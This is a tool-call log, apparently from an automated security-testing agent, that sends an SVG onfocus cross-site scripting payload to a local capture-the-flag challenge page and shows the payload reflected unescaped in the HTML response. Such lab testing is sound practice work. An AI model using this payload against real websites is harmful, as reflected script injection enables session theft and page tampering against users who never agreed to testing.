# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-7
- **Identifier**: probe_svg_focus_events
- **Call ID**: 3Kl9BtnGG8aUpO3dv1N1OkVQhZr

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: name=<svg autofocus tabindex=0 onfocus=alert('XSS')>
redirect-times: 3
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32831/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32831/page)
[info] request packet (243 bytes):
GET /page?name=%3Csvg+autofocus+tabindex%3D0+onfocus%3Dalert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:32831
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32831 is open
[info] dns: 483ns, connect: 793.283µs, server: 185.440938ms, total: 187.781655ms
[info] response: HTTP/1.0 200 OK (body size: 963)
[info] request packet [size:243] saved to /home/djx/yakit-projects/temp/http-request-2887275741.txt
[info] response packet [size:1118] saved to /home/djx/yakit-projects/temp/http-response-3528248343.txt
[info] response packet (1118 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 03:25:56 GMT
Content-Length: 963


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss14.css">
            <title>Dalgona - Triangle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    <svg autofocus tabindex=0 onfocus=alert('XSS')>
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
